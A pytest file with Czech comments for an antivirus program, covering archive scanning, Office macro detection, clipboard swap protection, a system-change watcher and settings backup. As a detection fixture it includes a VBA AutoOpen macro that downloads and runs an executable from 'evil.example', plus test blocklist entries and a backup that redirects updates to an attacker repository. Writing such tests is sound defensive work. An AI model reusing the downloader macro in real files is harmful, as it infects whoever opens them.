"""Testy funkcí verze 1.6: archivy 7z/RAR/ISO, makra v dokumentech Office, ochrana schránky,
hlídač systému (spouštění, služby, úlohy, hosts, DNS, proxy), skóre zabezpečení, záloha nastavení
a kontrola sestaveného programu."""

from __future__ import annotations

import hashlib
import io
import json
import shutil
import subprocess
import zipfile

import pytest

from antivir import archives, macros, security_check, settings_backup, sysguard
from antivir.clipboard import ClipboardGuard, address_kind, mask, urls
from antivir.config import Settings
from antivir.hijack import Item
from antivir.netshield import Blocklist
from antivir.scanner import MALWARE, SUSPICIOUS, Scanner
from antivir.signatures import SignatureDB

FAKE = b"antivir-test-fake-malware-v16"
FAKE_SHA = hashlib.sha256(FAKE).hexdigest()


@pytest.fixture(autouse=True)
def _data_dir(tmp_path, monkeypatch):
    monkeypatch.setenv("ANTIVIR_HOME", str(tmp_path / "data"))


@pytest.fixture()
def settings(tmp_path):
    s = Settings(tmp_path / "home" / "settings.json")
    s.set("watch_folders", [])
    s.set("scan_only_risky", False)
    return s


@pytest.fixture()
def scanner(tmp_path, settings):
    db = SignatureDB(tmp_path / "s.db")
    db.add_many([(FAKE_SHA, "Test.Fake16")])
    return Scanner(settings, db, None)


# ------------------------------------------------------------- 1. archivy
def _seven_zip(files: dict[str, bytes], password: str | None = None) -> bytes:
    py7zr = pytest.importorskip("py7zr")
    buf = io.BytesIO()
    kw = {"password": password, "header_encryption": False} if password else {}
    with py7zr.SevenZipFile(buf, "w", **kw) as zf:
        for name, data in files.items():
            zf.writestr(data, name)
    return buf.getvalue()


def _iso(files: dict[str, bytes]) -> bytes:
    pycdlib = pytest.importorskip("pycdlib")
    iso = pycdlib.PyCdlib()
    iso.new(interchange_level=3, joliet=3)
    for i, (name, data) in enumerate(files.items()):
        iso.add_fp(io.BytesIO(data), len(data), f"/F{i}.;1", joliet_path="/" + name)
    out = io.BytesIO()
    iso.write_fp(out)
    iso.close()
    return out.getvalue()


def test_kind_of():
    assert archives.kind_of(b"PK\x03\x04rest") == archives.ZIP
    assert archives.kind_of(b"7z\xbc\xaf\x27\x1c" + b"\0" * 10) == archives.SEVENZIP
    assert archives.kind_of(b"Rar!\x1a\x07\x01\x00") == archives.RAR
    assert archives.kind_of(b"\0" * 0x8001 + b"CD001" + b"\0" * 100) == archives.ISO
    assert archives.kind_of(b"MZ\x90\x00") is None
    assert archives.kind_of(b"") is None


def test_seven_zip_members():
    data = _seven_zip({"a.txt": b"hello", "dir/b.bin": FAKE})
    got = {m.name: m.data for m in archives.members(archives.SEVENZIP, data)}
    assert got == {"a.txt": b"hello", "dir/b.bin": FAKE}


def test_seven_zip_member_limit():
    data = _seven_zip({"big.bin": b"x" * 5000, "small.txt": b"ok"})
    got = {m.name: m.data for m in archives.members(archives.SEVENZIP, data, max_member=1000)}
    assert got["small.txt"] == b"ok"
    assert got["big.bin"] is None  # příliš velký – jen název


def test_seven_zip_password_lists_names():
    data = _seven_zip({"secret.exe": FAKE}, password="heslo")
    got = list(archives.members(archives.SEVENZIP, data))
    assert [m.name for m in got] == ["secret.exe"]
    assert got[0].data is None


def test_iso_members():
    data = _iso({"faktura.pdf.lnk": b"L\0\0\0", "setup.exe": FAKE})
    got = {m.name.lstrip("/"): m.data for m in archives.members(archives.ISO, data)}
    assert got["setup.exe"] == FAKE
    assert "faktura.pdf.lnk" in got


def test_scan_seven_zip_detects_signature(tmp_path, scanner):
    f = tmp_path / "zasilka.7z"
    f.write_bytes(_seven_zip({"readme.txt": b"hi", "payload.exe": FAKE}))
    r = scanner.scan_file(str(f))
    assert r.verdict == MALWARE
    assert any("payload.exe" in x.name for x in r.findings)


def test_scan_nested_zip_in_7z(tmp_path, scanner):
    inner = io.BytesIO()
    with zipfile.ZipFile(inner, "w") as zf:
        zf.writestr("deep.exe", FAKE)
    f = tmp_path / "outer.7z"
    f.write_bytes(_seven_zip({"inner.zip": inner.getvalue()}))
    assert scanner.scan_file(str(f)).verdict == MALWARE


def test_scan_iso_with_shortcut_is_suspicious(tmp_path, scanner):
    f = tmp_path / "dokument.iso"
    f.write_bytes(_iso({"dokument.pdf.lnk": b"L\0\0\0harmless", "data.txt": b"x"}))
    r = scanner.scan_file(str(f))
    assert r.verdict == SUSPICIOUS
    assert any("Obraz disku obsahuje" in x.name for x in r.findings)


def test_scan_iso_with_malware(tmp_path, scanner):
    f = tmp_path / "hra.img"
    f.write_bytes(_iso({"setup.exe": FAKE}))
    assert scanner.scan_file(str(f)).verdict == MALWARE


def test_scan_archives_off(tmp_path, scanner, settings):
    settings.set("scan_archives", False)
    f = tmp_path / "x.7z"
    f.write_bytes(_seven_zip({"payload.exe": FAKE}))
    assert scanner.scan_file(str(f)).verdict != MALWARE


@pytest.mark.skipif(shutil.which("tar") is None, reason="chybí tar")
def test_read_with_tar(tmp_path):
    src = tmp_path / "src"
    src.mkdir()
    (src / "a.exe").write_bytes(FAKE)
    (src / "big.bin").write_bytes(b"y" * 4000)
    arc = tmp_path / "x.tar"
    subprocess.run(["tar", "-cf", str(arc), "-C", str(src), "a.exe", "big.bin"], check=True)
    got = {m.name: m.data for m in archives.read_with_tar(shutil.which("tar"), str(arc), max_member=1000)}
    assert got == {"a.exe": FAKE, "big.bin": None}


def test_rar_without_tar_gives_nothing():
    assert list(archives._rar(b"Rar!\x1a\x07\x01\x00", "x.rar", 1000, tar=None)) == []


# --------------------------------------------------------------- 2. makra
VBA_EVIL = b'''Attribute VB_Name = "ThisDocument"
Sub AutoOpen()
  URLDownloadToFile 0, "http://evil.example/a.exe", "a.exe", 0, 0
  Shell "a.exe"
End Sub
'''


def test_macro_candidates():
    assert macros.is_candidate("x.bin", macros.OLE_MAGIC + b"\0" * 10)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("word/vbaProject.bin", b"x")
    assert macros.is_candidate("x.docm", buf.getvalue())
    assert macros.is_candidate("x.xlsm", b"anything")
    assert not macros.is_candidate("x.txt", b"hello")


def test_macro_classify():
    evil = [("AutoExec", "AutoOpen", ""), ("Suspicious", "URLDownloadToFile", ""), ("Suspicious", "Shell", "")]
    assert macros.classify(evil)[0].severity == MALWARE
    dl = [("AutoExec", "Document_Open", ""), ("Suspicious", "XMLHTTP", "")]
    assert macros.classify(dl)[0].severity == SUSPICIOUS
    assert macros.classify([("Suspicious", "Shell", "")]) == []  # bez automatického spuštění
    assert macros.classify([], stomping=True)[0].severity == SUSPICIOUS
    assert macros.classify([("AutoExec", "AutoOpen", "")]) == []
    url = [("AutoExec", "AutoOpen", ""), ("Suspicious", "Shell", ""), ("IOC", "http://x.example/a.exe?x=1", "URL")]
    assert macros.classify(url)[0].severity == MALWARE


def test_check_macros_real_vba():
    pytest.importorskip("oletools.olevba")
    found = macros.check_macros("faktura.doc", VBA_EVIL)
    assert found and found[0].severity == MALWARE
    assert macros.check_macros("x.doc", b"Sub Hello()\n MsgBox 1\nEnd Sub\n") == []


def test_scan_document_with_macro(tmp_path, scanner, settings):
    pytest.importorskip("oletools.olevba")
    f = tmp_path / "faktura.doc"
    f.write_bytes(VBA_EVIL)
    assert scanner.scan_file(str(f)).verdict == MALWARE
    settings.set("scan_macros", False)
    assert scanner.scan_file(str(f)).verdict != MALWARE


# ------------------------------------------------------------ 3. schránka
BTC_A = "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"
BTC_B = "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh"


def test_address_kind():
    assert address_kind(BTC_A) == "adresa Bitcoin"
    assert address_kind("1BoatSLRHtKNngkdXEeobR76b53LETtpyT") == "adresa Bitcoin"
    assert address_kind("0x52908400098527886E0F7030069857D2E4169EE7") == "adresa Ethereum"
    assert address_kind("CZ6508000000192000145399") == "číslo účtu IBAN"
    assert address_kind("CZ65 0800 0000 1920 0014 5399") == "číslo účtu IBAN"
    assert address_kind("19-2000145399/0800") == "číslo účtu"
    assert address_kind("2000145399/0800") == "číslo účtu"
    assert address_kind("ahoj světe") is None
    assert address_kind("") is None
    assert address_kind(BTC_A + "\n" + BTC_B) is None


def test_mask_and_urls():
    assert mask(BTC_A) == "bc1qar…5mdq"
    assert mask("krátký") == "krátký"
    assert urls("viz https://a.example/x a www.b.example") == ["https://a.example/x", "www.b.example"]


class Clock:
    def __init__(self):
        self.t = 100.0

    def __call__(self):
        return self.t


def test_clipboard_swap_detected():
    clock = Clock()
    seen = []
    g = ClipboardGuard(on_alert=seen.append, clock=clock)
    assert g.process(BTC_A) == []
    clock.t += 0.4
    alerts = g.process(BTC_B, (1234, "zlo.exe", r"C:\Temp\zlo.exe"))
    assert len(alerts) == 1 and alerts[0].kind == "swap"
    assert alerts[0].original == BTC_A and alerts[0].replaced == BTC_B
    assert alerts[0].pid == 1234 and "zlo.exe" in alerts[0].detail
    assert seen == alerts


def test_clipboard_no_swap_when_slow_or_other_kind():
    clock = Clock()
    g = ClipboardGuard(clock=clock)
    g.process(BTC_A)
    clock.t += 10  # uživatel zkopíroval jinou adresu až po chvíli
    assert g.process(BTC_B) == []
    clock.t += 0.2
    assert g.process("0x52908400098527886E0F7030069857D2E4169EE7") == []  # jiný druh adresy
    assert g.process("0x52908400098527886E0F7030069857D2E4169EE7") == []  # stejný text


def test_clipboard_reformatted_not_swap():
    clock = Clock()
    g = ClipboardGuard(clock=clock)
    g.process("CZ65 0800 0000 1920 0014 5399")
    clock.t += 0.2
    assert g.process("CZ6508000000192000145399") == []  # jen bez mezer – není podvržení
    clock.t += 0.2
    assert g.process("CZ6508000000192000145398")[0].kind == "swap"


def test_registry_watch_keys_are_narrow():
    assert ("HKLM", sysguard.SERVICES_KEY, False) in sysguard.WATCH_KEYS
    assert all(len(k) == 3 for k in sysguard.WATCH_KEYS)


def test_clipboard_restored_not_reported():
    clock = Clock()
    g = ClipboardGuard(clock=clock)
    g.process(BTC_A)
    clock.t += 0.3
    assert g.process(BTC_B)
    g.mark_restored(BTC_A)
    clock.t += 0.3
    assert g.process(BTC_A) == []


def test_clipboard_dangerous_link(tmp_path):
    bl = Blocklist(tmp_path / "bl.json")
    bl.domains = {"zlo.example": "phishing (test)"}
    bl.ips = {"203.0.113.9": "C2 (test)"}
    g = ClipboardGuard(blocklist=bl)
    a = g.process("Klikněte: https://login.zlo.example/banka")
    assert len(a) == 1 and a[0].kind == "link" and "zlo.example" in a[0].detail
    assert g.process("http://203.0.113.9/x")[0].kind == "link"
    assert g.process("https://www.seznam.cz/") == []


# -------------------------------------------------------- 4+5. hlídač systému
class Src:
    def __init__(self):
        self.autoruns = {"r1": {"kind": "registry", "location": r"HKCU\...\Run", "name": "OneDrive",
                                "command": r"C:\Users\u\OneDrive.exe /background"}}
        self.services = {"Spooler": {"command": r"C:\Windows\System32\spoolsv.exe", "type": 0x10}}
        self.tasks: dict = {}
        self.proxy = {"ProxyEnable": 0}
        self.dns = ["192.168.1.1"]
        self.hosts = Item("hosts", "Systém", "Soubor hosts", "ok", "Bez úprav.")

    def sources(self):
        return {"autoruns": lambda: dict(self.autoruns), "services": lambda: dict(self.services),
                "tasks": lambda: dict(self.tasks), "proxy": lambda: dict(self.proxy),
                "dns": lambda: list(self.dns), "hosts": lambda: self.hosts}


@pytest.fixture()
def guard(tmp_path, settings):
    src = Src()
    seen = []
    g = sysguard.SystemGuard(settings, seen.append, store=tmp_path / "sg.json", sources=src.sources())
    g.src_state, g.seen = src, seen
    return g


def test_sysguard_first_run_is_silent(guard):
    assert guard.check_all() == []
    assert guard.seen == []


def test_sysguard_new_autorun(guard):
    guard.check_all()
    guard.src_state.autoruns["r2"] = {"kind": "registry", "location": r"HKCU\...\Run", "name": "Updater",
                                      "command": r'"C:\Users\u\AppData\Roaming\upd.exe" -s'}
    alerts = guard.check_items("autoruns")
    assert len(alerts) == 1 and alerts[0].kind == "autorun" and "Updater" in alerts[0].title
    assert alerts[0].entry.command.endswith("-s")
    assert guard.check_items("autoruns") == []  # podruhé už známé


def test_sysguard_changed_command(guard):
    guard.check_all()
    guard.src_state.autoruns["r1"] = dict(guard.src_state.autoruns["r1"], command=r"C:\Temp\evil.exe")
    assert len(guard.check_items("autoruns")) == 1


def test_sysguard_own_entry_ignored(guard):
    guard.check_all()
    guard.src_state.autoruns["me"] = {"kind": "registry", "location": "HKCU", "name": "Antivir",
                                      "command": r"C:\Program Files\Antivir\Antivir.exe --minimized"}
    assert guard.check_items("autoruns") == []


def test_sysguard_new_service_and_task(guard):
    guard.check_all()
    guard.src_state.services["EvilSvc"] = {"command": r"\??\C:\Temp\evil.sys", "type": 0x1}
    guard.src_state.services["Weird"] = {"command": "x", "type": 0x100}  # neznámý typ – ignorovat
    guard.src_state.tasks["t1"] = {"kind": "task", "location": r"\Microsoft\Evil", "name": "Evil",
                                   "command": r"C:\Temp\evil.exe"}
    s = guard.check_items("services")
    assert len(s) == 1 and s[0].kind == "service" and "ovladač" in s[0].title
    t = guard.check_items("tasks")
    assert len(t) == 1 and t[0].kind == "task"


def test_sysguard_store_persists(tmp_path, settings, guard):
    guard.check_all()
    guard.src_state.autoruns["r9"] = {"kind": "startup", "location": "x", "name": "n.lnk", "command": "c"}
    g2 = sysguard.SystemGuard(settings, None, store=tmp_path / "sg.json", sources=guard.src_state.sources())
    g2.known = g2._load()
    assert len(g2.check_items("autoruns")) == 1


def test_sysguard_accept(guard):
    guard.accept("autoruns", "x", {"command": "c"})
    assert json.loads(guard.store.read_text(encoding="utf-8"))["autoruns"]["x"] == {"command": "c"}
    guard.accept("autoruns", "x", None)
    assert "x" not in guard.known["autoruns"]


def test_sysguard_proxy_and_dns(guard):
    guard.check_all()
    guard.src_state.proxy = {"ProxyEnable": 1, "ProxyServer": "203.0.113.5:8080"}
    guard.src_state.dns = ["192.168.1.1", "45.9.148.200"]
    alerts = guard.check_network()
    assert {a.kind for a in alerts} == {"proxy", "dns"}
    assert guard.check_network() == []  # beze změny
    guard.src_state.dns = ["192.168.1.1", "1.1.1.1"]  # známý veřejný DNS – v pořádku
    assert guard.check_network() == []


def test_sysguard_hosts(guard):
    guard.check_all()
    guard.src_state.hosts = Item("hosts", "Systém", "Soubor hosts", "bad", "Přesměrování: www.banka.cz")
    a = guard.check_hosts()
    assert len(a) == 1 and a[0].kind == "hosts"
    assert guard.check_hosts() == []


def test_sysguard_failing_source(guard):
    guard.src["autoruns"] = lambda: (_ for _ in ()).throw(OSError("x"))
    assert guard.check_items("autoruns") == []


def test_service_command(monkeypatch):
    monkeypatch.setenv("SystemRoot", r"C:\Windows")
    assert sysguard._service_command(r"\SystemRoot\System32\drivers\x.sys") == r"C:\Windows\System32\drivers\x.sys"
    assert sysguard._service_command(r"\??\C:\Temp\evil.sys") == r"C:\Temp\evil.sys"
    assert sysguard._service_command(r"system32\drivers\y.sys").endswith(r"system32\drivers\y.sys")
    assert sysguard._service_command(r'"C:\P\a.exe" -k') == r'"C:\P\a.exe" -k'


def test_diff_new():
    old = {"a": {"command": "1"}, "b": {"command": "2"}}
    new = {"a": {"command": "1"}, "b": {"command": "3"}, "c": {"command": "4"}}
    assert sorted(sysguard.diff_new(old, new)) == ["b", "c"]


# ------------------------------------------------------- 9. skóre zabezpečení
def test_security_score():
    C = security_check.Check
    assert security_check.score([C("x", "X", security_check.OK, "")]) == (100, [])
    value, gains = security_check.score([
        C("antivirus", "Antivirus", security_check.BAD, ""),
        C("x", "Něco", security_check.WARN, ""),
        C("y", "Info", security_check.INFO, ""),
    ])
    assert value == 100 - 30 - 8 - 3
    assert gains[0] == ("Antivirus", 30)
    text = security_check.score_text(value, gains)
    assert "59/100" in text and "Antivirus (+30)" in text
    assert "výborně" in security_check.score_text(100, [])
    many = [C(f"c{i}", "t", security_check.BAD, "") for i in range(10)]
    assert security_check.score(many)[0] == 0


# ------------------------------------------------------ 10. záloha nastavení
def test_backup_roundtrip(tmp_path, settings):
    settings.set("exclusions", [r"C:\Hry"])
    settings.set("scan_macros", False)
    settings.set("abusech_auth_key", "K" * 40)
    settings.set("stats_blocked", 7)
    settings.set("vt_count", 3)
    path = tmp_path / "zaloha.json"
    settings_backup.save(settings, path)
    data = json.loads(path.read_text(encoding="utf-8"))
    assert data["format"] == settings_backup.FORMAT
    stored = data["settings"]
    assert stored["exclusions"] == [r"C:\Hry"] and stored["scan_macros"] is False
    assert "abusech_auth_key" not in stored  # bez klíčů
    assert not any(k.startswith(("last_", "stats_")) for k in stored)
    assert "vt_count" not in stored and "update_repo" not in stored

    other = Settings(tmp_path / "other" / "settings.json")
    changed, skipped = settings_backup.restore(other, path)
    assert "exclusions" in changed and "scan_macros" in changed
    assert other.get("exclusions") == [r"C:\Hry"] and other.get("scan_macros") is False
    assert skipped == []


def test_backup_with_secrets(tmp_path, settings):
    settings.set("abusech_auth_key", "K" * 40)
    payload = settings_backup.export_data(settings, include_secrets=True)
    assert payload["settings"]["abusech_auth_key"] == "K" * 40
    other = Settings(tmp_path / "o" / "settings.json")
    settings_backup.apply(other, settings_backup.parse(json.dumps(payload))[0])
    assert other.get("abusech_auth_key") == "K" * 40


def test_backup_rejects_bad_values(tmp_path, settings):
    evil = {"format": settings_backup.FORMAT, "settings": {
        "update_repo": "attacker/repo",        # zdroj aktualizací se nepřebírá
        "auto_quarantine": "yes",              # špatný typ
        "max_file_size_mb": True,              # bool místo čísla
        "exclusions": [{"x": 1}],              # špatný obsah seznamu
        "unknown_key": 1,
        "last_update": 5,
        "watch_folders": [r"C:\Data"],
        "max_file_size_mb_ok": 1,
        "scan_threads": 4,
    }}
    good, skipped = settings_backup.parse(json.dumps(evil))
    assert good == {"watch_folders": [r"C:\Data"], "scan_threads": 4}
    assert set(skipped) == set(evil["settings"]) - set(good)
    with pytest.raises(ValueError):
        settings_backup.parse("{nope")
    with pytest.raises(ValueError):
        settings_backup.parse(json.dumps({"settings": {}}))


def test_backup_empty_secret_keeps_existing(tmp_path, settings):
    settings.set("abusech_auth_key", "K" * 40)
    settings_backup.apply(settings, {"abusech_auth_key": ""})
    assert settings.get("abusech_auth_key") == "K" * 40


# ---------------------------------------------- 8. průvodce, 11. sestavení
def test_valid_auth_key():
    pytest.importorskip("tkinter")
    from antivir.gui.wizard import valid_auth_key

    assert valid_auth_key("a1B2" * 12)
    assert not valid_auth_key("short")
    assert not valid_auth_key("has space " * 4)


def test_selftest(tmp_path):
    pytest.importorskip("py7zr")
    from antivir.cli import main

    out = tmp_path / "selftest.txt"
    rc = main(["selftest", str(out)])
    text = out.read_text(encoding="utf-8")
    assert "OK   7z round-trip" in text
    assert rc == 0, text


def test_ensure_std_streams(monkeypatch):
    import sys

    monkeypatch.setattr(sys, "stdout", None)
    monkeypatch.setattr(sys, "stderr", None)
    macros.ensure_std_streams()
    assert sys.stdout is not None and sys.stderr is not None
    sys.stdout.write("x")
    sys.stdout.flush()
    sys.stdout.close()
    sys.stderr.close()


def test_requirements_list_new_libraries():
    from pathlib import Path

    req = (Path(__file__).resolve().parent.parent / "requirements.txt").read_text(encoding="utf-8")
    for lib in ("py7zr", "pycdlib", "oletools"):
        assert lib in req
